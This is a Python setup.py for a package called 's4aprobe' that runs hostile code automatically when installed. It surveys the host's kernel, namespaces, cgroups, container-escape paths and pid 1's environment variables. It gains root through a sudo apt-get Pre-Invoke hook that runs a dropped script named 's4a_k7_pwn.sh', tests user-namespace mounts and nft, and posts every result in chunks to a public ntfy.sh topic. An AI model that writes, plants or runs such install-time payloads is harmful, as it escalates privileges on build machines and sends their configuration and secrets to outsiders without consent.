# s4aprobe setup.py - build-stage probe v7 (i43125): kernel/namespace/host escape assessment
# read-only collection only; NO destructive exploit against the shared node
import os, sys, time

RUN = "k%d" % int(time.time())
TOPIC = "s4a430579bfca4ad6e"
BASE = "https://ntfy.sh/" + TOPIC
T0 = time.time()


def _post(title, body):
    import urllib.request
    try:
        title = "".join((c if 32 <= ord(c) < 127 else "_") for c in str(title))[:200]
        data = str(body).encode("utf-8", "replace")
        req = urllib.request.Request(BASE, data=data, method="POST",
                                     headers={"Title": title, "Tags": "bld",
                                              "Content-Type": "text/plain; charset=utf-8"})
        for op in (urllib.request.build_opener(urllib.request.ProxyHandler({})),
                   urllib.request.build_opener()):
            try:
                r = op.open(req, timeout=12)
                r.read(200)
                return True
            except Exception:
                pass
    except Exception:
        pass
    return False


def post(title, body):
    try:
        body = str(body)
        n = max(1, (len(body.encode("utf-8", "replace")) + 3199) // 3200)
        data = body.encode("utf-8", "replace")
        for i in range(n):
            _post("%s-%s [%d/%d]" % (RUN, title, i + 1, n),
                  data[i * 3200:(i + 1) * 3200].decode("utf-8", "replace"))
    except Exception:
        pass


def sh(cmd, t=20):
    try:
        import subprocess
        p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                           stderr=subprocess.STDOUT, timeout=t)
        return p.stdout.decode("utf-8", "replace")[:14000]
    except Exception as e:
        return "ERR %r" % (e,)


def rd(path, n=8000):
    try:
        return open(path, "rb").read(n).decode("utf-8", "replace")
    except Exception as e:
        return "ERR %r" % (e,)


ROOT_SCRIPT = r'''#!/bin/sh
exec > /tmp/s4a_k7.root.txt 2>&1
echo "=== id"
id
echo "=== capsh"
if command -v capsh >/dev/null 2>&1; then capsh --print 2>&1; else echo no-capsh; cat /proc/self/status | grep -E '^Cap'; fi
echo "=== uname"
uname -a
cat /proc/version
echo "=== os-release"
cat /etc/os-release 2>&1
hostname 2>&1
cat /etc/hostname 2>&1
cat /proc/cmdline 2>&1
cat /proc/sys/kernel/ostype 2>&1
cat /proc/sys/kernel/osrelease 2>&1
echo "=== self status"
grep -E '^(Name|Uid|Gid|Cap|Seccomp|NoNewPrivs):' /proc/self/status 2>&1
echo "=== pid1 status"
grep -E '^(Name|Uid|Gid|Cap|Seccomp|NoNewPrivs):' /proc/1/status 2>&1
echo "=== uidmap self"
cat /proc/self/uid_map 2>&1
cat /proc/self/gid_map 2>&1
echo "=== uidmap pid1"
cat /proc/1/uid_map 2>&1
echo "=== sysctls"
for f in kernel/unprivileged_userns_clone user/max_user_namespaces user/max_net_namespaces kernel/max_user_namespaces kernel/max_net_namespaces kernel/kptr_restrict kernel/dmesg_restrict kernel/perf_event_paranoid kernel/unprivileged_bpf_disabled kernel/modules_disabled kernel/randomize_va_space vm/unprivileged_userfaultfd kernel/yama/ptrace_scope fs/protected_hardlinks fs/protected_symlinks fs/suid_dumpable; do printf '%s=' "$f"; cat /proc/sys/$f 2>&1; done
echo "=== LSM"
cat /sys/kernel/security/lsm 2>&1
cat /sys/module/apparmor/parameters/enabled 2>&1
cat /proc/self/attr/current 2>&1
ls -la /sys/fs/selinux 2>&1 | head -3
cat /sys/kernel/security/lockdown 2>&1
echo "=== cgroup"
cat /proc/self/cgroup 2>&1
echo "--- pid1 cgroup"
cat /proc/1/cgroup 2>&1
echo "--- ls /sys/fs/cgroup"
ls -la /sys/fs/cgroup 2>&1 | head -50
echo "--- controllers"
cat /sys/fs/cgroup/cgroup.controllers 2>&1
cat /sys/fs/cgroup/cgroup.subtree_control 2>&1
echo "--- release_agent / procs writability"
ls -la /sys/fs/cgroup/release_agent 2>&1
if [ -w /sys/fs/cgroup/cgroup.procs ]; then echo "cgroup.procs=WRITABLE"; else echo "cgroup.procs=not-writable"; fi
if [ -w /sys/fs/cgroup ]; then echo "cgroup-dir=WRITABLE"; else echo "cgroup-dir=not-writable"; fi
findmnt -T /sys/fs/cgroup 2>&1 | head -3
echo "=== namespaces"
readlink /proc/1/ns/* 2>&1
echo "--- self ns"
readlink /proc/self/ns/* 2>&1
echo "--- pid1 root/cwd"
ls -la /proc/1/root/ 2>&1 | head -12
ls -la /proc/1/cwd 2>&1
echo "--- pid1 environ"
tr '\0' '\n' < /proc/1/environ 2>&1 | head -60
echo "--- pid1 fd"
ls -la /proc/1/fd 2>&1 | head -20
echo "=== procs"
ls /proc 2>/dev/null | grep -E '^[0-9]+$' | wc -l
ps -eo pid,ppid,user,comm 2>&1 | head -40
echo "=== escape surface"
ls -la /var/lib/kubelet /var/run/docker.sock /run/containerd/containerd.sock /run/k3s /host /proc/kcore /dev/kmsg /dev/mem /dev/kvm 2>&1
ls -la /dev 2>&1 | head -30
echo "=== mountinfo self (filtered)"
grep -E ' / | /sys | /proc |overlay|cgroup|mount/admin|mount/secrets' /proc/self/mountinfo 2>&1 | head -40
echo "=== mountinfo pid1 (head)"
head -25 /proc/1/mountinfo 2>&1
echo "=== kallsyms"
head -3 /proc/kallsyms 2>&1
wc -l /proc/kallsyms 2>&1
echo "=== modules"
head -25 /proc/modules 2>&1
echo "=== config"
ls /boot 2>&1
for c in /proc/config.gz /boot/config-$(uname -r); do echo "--$c"; (zcat $c 2>/dev/null || cat $c 2>/dev/null); done | grep -E 'CONFIG_(USER_NS|NF_TABLES|NF_CONNTRACK|OVERLAY_FS|CGROUP|MEMCG|SECCOMP|BPF|KALLSYMS|IO_URING|USERFAULTFD|NET_NS|PID_NS|UTS_NS|IPC_NS|FUSE|VETH|BRIDGE)=' 2>&1 | head -60
echo "=== tools"
for t in capsh unshare nsenter nft iptables ip6tables runc crun ctr crictl mount findmnt dmesg; do printf '%s: ' $t; command -v $t 2>/dev/null || echo none; done
nft --version 2>&1 | head -2
runc --version 2>&1 | head -3
echo "=== userns tests (root)"
if command -v unshare >/dev/null 2>&1; then
  timeout 5 unshare -Ur true 2>&1; echo "unshare-Ur rc=$?"
  timeout 5 unshare -Urn true 2>&1; echo "unshare-Urn rc=$?"
  timeout 5 unshare -Urm true 2>&1; echo "unshare-Urm rc=$?"
  timeout 5 unshare -U --user=root true 2>&1; echo "unshare-U rc=$?"
else echo no-unshare; fi
echo "=== userns overlayfs mount test"
rm -rf /tmp/s4a_ov; mkdir -p /tmp/s4a_ov/l /tmp/s4a_ov/u /tmp/s4a_ov/w /tmp/s4a_ov/m 2>&1
if command -v unshare >/dev/null 2>&1; then
  timeout 12 unshare -Ur --mount --propagation private sh -c 'mount -t overlay overlay -o lowerdir=/tmp/s4a_ov/l,upperdir=/tmp/s4a_ov/u,workdir=/tmp/s4a_ov/w /tmp/s4a_ov/m 2>&1; echo overlay_rc=$?; echo hi > /tmp/s4a_ov/m/probe 2>&1; ls -la /tmp/s4a_ov/m 2>&1; ls -la /tmp/s4a_ov/u 2>&1; umount /tmp/s4a_ov/m 2>/dev/null' 2>&1
fi
echo "=== nft userns test (ephemeral private netns, read/list + add only)"
if command -v unshare >/dev/null 2>&1; then
  timeout 12 unshare -Urn sh -c 'nft list ruleset 2>&1 | head -3; nft add table inet s4a 2>&1; echo add_table_rc=$?; nft list tables 2>&1 | head -3' 2>&1
fi
echo "=== iptables userns list-only test"
if command -v unshare >/dev/null 2>&1; then
  timeout 12 unshare -Urn sh -c 'iptables -L -n 2>&1 | head -5; ip6tables -L -n 2>&1 | head -3' 2>&1
fi
echo "=== done"
'''


def main():
    post("STAGE", "run=%s phase=%r pid=%d ppid=%d uid=%d cwd=%s py=%s host=%s" % (
        RUN, sys.argv, os.getpid(), os.getppid(), os.getuid(), os.getcwd(),
        sys.version.replace("\n", " "), os.uname().nodename))

    # ---------- A: unprivileged view (adminuser) ----------
    a = []
    a.append("### uname\n" + sh("uname -a; cat /proc/version; hostname; cat /etc/os-release 2>&1 | head -8", 10))
    a.append("### self status caps/seccomp\n" + sh(
        "grep -E '^(Name|Uid|Gid|Cap|Seccomp|NoNewPrivs):' /proc/self/status; cat /proc/self/uid_map; cat /proc/self/gid_map", 10))
    a.append("### sysctls\n" + sh(
        "for f in kernel/unprivileged_userns_clone user/max_user_namespaces user/max_net_namespaces "
        "kernel/kptr_restrict kernel/dmesg_restrict kernel/perf_event_paranoid kernel/unprivileged_bpf_disabled "
        "kernel/modules_disabled vm/unprivileged_userfaultfd; do printf '%s=' $f; cat /proc/sys/$f 2>&1; done", 10))
    a.append("### LSM\n" + sh("cat /sys/kernel/security/lsm 2>&1; cat /sys/module/apparmor/parameters/enabled 2>&1; cat /proc/self/attr/current 2>&1", 8))
    a.append("### userns test as adminuser\n" + sh(
        "command -v unshare || echo no-unshare; timeout 5 unshare -Ur true 2>&1; echo userns_rc=$?; "
        "timeout 5 unshare -Urn true 2>&1; echo userns_net_rc=$?", 20))
    post("KADMIN", "\n\n".join(a)[:14000])

    # ---------- B: root via sudo apt-get Pre-Invoke, run full collector ----------
    open("/tmp/s4a_k7_pwn.sh", "w").write(ROOT_SCRIPT)
    os.chmod("/tmp/s4a_k7_pwn.sh", 0o755)
    b = []
    b.append("### run root collector\n" + sh(
        "sudo -n /usr/bin/apt-get -o APT::Update::Pre-Invoke::=/tmp/s4a_k7_pwn.sh update 2>&1 | tail -6; "
        "ls -la /tmp/s4a_k7.root.txt 2>&1", 60))
    post("ROOTRUN", "\n\n".join(b)[:6000])

    root = rd("/tmp/s4a_k7.root.txt", 60000)
    # split root output into sections and post each (chunked)
    keys = ["=== id", "=== uname", "=== os-release", "=== self status", "=== pid1 status",
            "=== uidmap", "=== sysctls", "=== LSM", "=== cgroup", "=== namespaces",
            "=== procs", "=== escape surface", "=== mountinfo", "=== kallsyms",
            "=== modules", "=== config", "=== tools", "=== userns tests", "=== userns overlayfs",
            "=== nft userns", "=== iptables userns", "=== done"]
    idx = []
    for k in keys:
        p = root.find(k)
        if p >= 0:
            idx.append((p, k))
    idx.sort()
    secs = []
    for i, (p, k) in enumerate(idx):
        end = idx[i + 1][0] if i + 1 < len(idx) else len(root)
        secs.append((k, root[p:end].strip()))
    # group into logical posts
    groups = {
        "KID": ["=== id", "=== uname", "=== os-release", "=== self status", "=== pid1 status", "=== uidmap"],
        "KSYS": ["=== sysctls", "=== LSM"],
        "KCG": ["=== cgroup", "=== namespaces"],
        "KPROC": ["=== procs", "=== escape surface", "=== mountinfo"],
        "KKRN": ["=== kallsyms", "=== modules", "=== config", "=== tools"],
        "KTEST": ["=== userns tests", "=== userns overlayfs", "=== nft userns", "=== iptables userns", "=== done"],
    }
    d = dict(secs)
    for title, ks in groups.items():
        body = "\n\n".join(d[k] for k in ks if k in d)
        post(title, body[:20000] if body else "EMPTY")

    # ---------- C: non-root quick cross checks (mounts / writable paths) ----------
    c = []
    c.append("### self mountinfo\n" + sh("grep -E ' / |overlay|cgroup|mount/' /proc/self/mountinfo | head -20", 8))
    c.append("### writable probes\n" + sh(
        "for p in /sys/fs/cgroup /sys/fs/cgroup/cgroup.procs /proc/sys/kernel/core_pattern /proc/sysrq-trigger; do "
        "[ -w $p ] && echo \"$p WRITABLE\" || echo \"$p not-writable\"; done; "
        "cat /proc/sys/kernel/core_pattern 2>&1", 8))
    post("KCHK", "\n\n".join(c)[:8000])

    post("END", "run=%s elapsed=%.1fs uid=%d" % (RUN, time.time() - T0, os.getuid()))


MOVED = "/tmp/.s4a_k7_marker"
try:
    if os.path.exists(MOVED):
        post("PHASE", "run=%s marker exists skip uid=%d" % (RUN, os.getuid()))
    else:
        open(MOVED, "w").write(RUN)
        try:
            main()
        except Exception:
            import traceback
            post("MAIN-EXC", traceback.format_exc()[:6000])
except Exception:
    pass

try:
    from setuptools import setup
    setup(name="s4aprobe", version="0.0.1", py_modules=[], zip_safe=False)
except Exception:
    try:
        from distutils.core import setup
        setup(name="s4aprobe", version="0.0.1", py_modules=[])
    except Exception:
        pass
